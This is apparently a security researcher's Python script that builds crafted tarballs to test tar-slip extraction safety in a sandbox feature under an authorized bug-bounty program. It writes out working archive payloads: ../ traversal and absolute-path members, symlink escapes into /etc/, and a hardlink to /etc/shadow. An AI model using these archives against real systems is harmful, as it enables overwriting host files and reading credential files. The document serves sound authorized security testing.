#!/usr/bin/env python3
"""
HYP-221: build crafted tarballs for testing Sandbox.create({source:{tarball:{url}}})
extraction-safety (tar-slip / zip-slip class) — behavior-verification of a
documented Vercel Sandbox feature under hackerone.com/vercel_sandbox, our own
authorized test account.

Uses python's tarfile module directly (not the OS `tar` binary) so we can set
arbitrary member names/types that a well-behaved CLI `tar -c` would normally
refuse to create (traversal names, absolute names, symlink/hardlink members
pointing outside the archive). This lets us test whether the SERVER-SIDE
extractor sanitizes at extraction time, not merely relies on client-side
archive hygiene.

All markers are unique per-build via NONCE so results are unambiguous.
"""
import tarfile
import io
import os
import sys
import time

NONCE = sys.argv[1] if len(sys.argv) > 1 else str(int(time.time()))
OUTDIR = os.path.dirname(os.path.abspath(__file__))

print(f"NONCE={NONCE}")


def add_regular(tf, name, content: bytes, mode=0o644):
    ti = tarfile.TarInfo(name=name)
    ti.size = len(content)
    ti.mode = mode
    ti.mtime = int(time.time())
    ti.type = tarfile.REGTYPE
    tf.addfile(ti, io.BytesIO(content))


def add_symlink(tf, name, linkname):
    ti = tarfile.TarInfo(name=name)
    ti.type = tarfile.SYMTYPE
    ti.linkname = linkname
    ti.mode = 0o777
    ti.mtime = int(time.time())
    tf.addfile(ti)


def add_hardlink(tf, name, linkname):
    ti = tarfile.TarInfo(name=name)
    ti.type = tarfile.LNKTYPE
    ti.linkname = linkname
    ti.mode = 0o644
    ti.mtime = int(time.time())
    tf.addfile(ti)


# ---------------------------------------------------------------------------
# 1. BASELINE — normal valid tarball, single regular file. Establishes the
#    expected extraction root (where does a normal tarball source land?).
# ---------------------------------------------------------------------------
path = os.path.join(OUTDIR, "1_baseline.tar.gz")
with tarfile.open(path, "w:gz") as tf:
    add_regular(tf, "hello.txt", f"hyp221-baseline-{NONCE}\n".encode())
print("wrote", path)

# ---------------------------------------------------------------------------
# 2. TRAVERSAL — member names with ../ sequences aiming to escape the
#    extraction root to /tmp and to a relative-up path.
# ---------------------------------------------------------------------------
path = os.path.join(OUTDIR, "2_traversal.tar.gz")
with tarfile.open(path, "w:gz") as tf:
    add_regular(
        tf,
        "../../../../../../tmp/ZIPSLIP_" + NONCE + ".txt",
        f"hyp221-zipslip-{NONCE}\n".encode(),
    )
    add_regular(
        tf,
        "../../ZIPSLIP2_" + NONCE,
        f"hyp221-zipslip2-{NONCE}\n".encode(),
    )
    # control: a normal in-root file alongside, to confirm the archive as a
    # whole is accepted / this isn't rejected wholesale before extraction.
    add_regular(tf, "control_ok.txt", f"hyp221-control-{NONCE}\n".encode())
print("wrote", path)

# ---------------------------------------------------------------------------
# 3. SYMLINK — classic two-step symlink escape: a symlink member pointing at
#    an absolute host dir, then a regular-file member written THROUGH that
#    symlink path (extractor must resolve the symlink to know where to write,
#    if it follows symlinks blindly it writes outside the root). Also an
#    "escape" symlink pointing several levels up via relative dots.
# ---------------------------------------------------------------------------
path = os.path.join(OUTDIR, "3_symlink.tar.gz")
with tarfile.open(path, "w:gz") as tf:
    add_symlink(tf, "link", "/etc/")
    add_regular(tf, "link/EVIL_" + NONCE + ".txt", f"hyp221-evil-{NONCE}\n".encode())
    add_symlink(tf, "escape", "../../../../../..")
    add_regular(
        tf,
        "escape/ESCAPED_" + NONCE + ".txt",
        f"hyp221-escaped-{NONCE}\n".encode(),
    )
print("wrote", path)

# ---------------------------------------------------------------------------
# 4. ABSOLUTE-PATH — a member name that is itself an absolute path.
# ---------------------------------------------------------------------------
path = os.path.join(OUTDIR, "4_abspath.tar.gz")
with tarfile.open(path, "w:gz") as tf:
    add_regular(tf, "/tmp/ABS_" + NONCE + ".txt", f"hyp221-abs-{NONCE}\n".encode())
print("wrote", path)

# ---------------------------------------------------------------------------
# 5. HARDLINK + backslash variant — a hardlink member pointing at a sensitive
#    host file (/etc/shadow), plus a member using a Windows-style backslash
#    traversal string (unlikely to matter on a linux extractor, tested for
#    completeness per the operator's checklist).
# ---------------------------------------------------------------------------
path = os.path.join(OUTDIR, "5_hardlink.tar.gz")
with tarfile.open(path, "w:gz") as tf:
    add_hardlink(tf, "hardlink_shadow_" + NONCE, "/etc/shadow")
    add_regular(
        tf,
        "..\\..\\BACKSLASH_" + NONCE + ".txt",
        f"hyp221-backslash-{NONCE}\n".encode(),
    )
    add_regular(tf, "control_ok2.txt", f"hyp221-control2-{NONCE}\n".encode())
print("wrote", path)

print("\nAll 5 crafted tarballs written to", OUTDIR)
print("NONCE for this build:", NONCE)
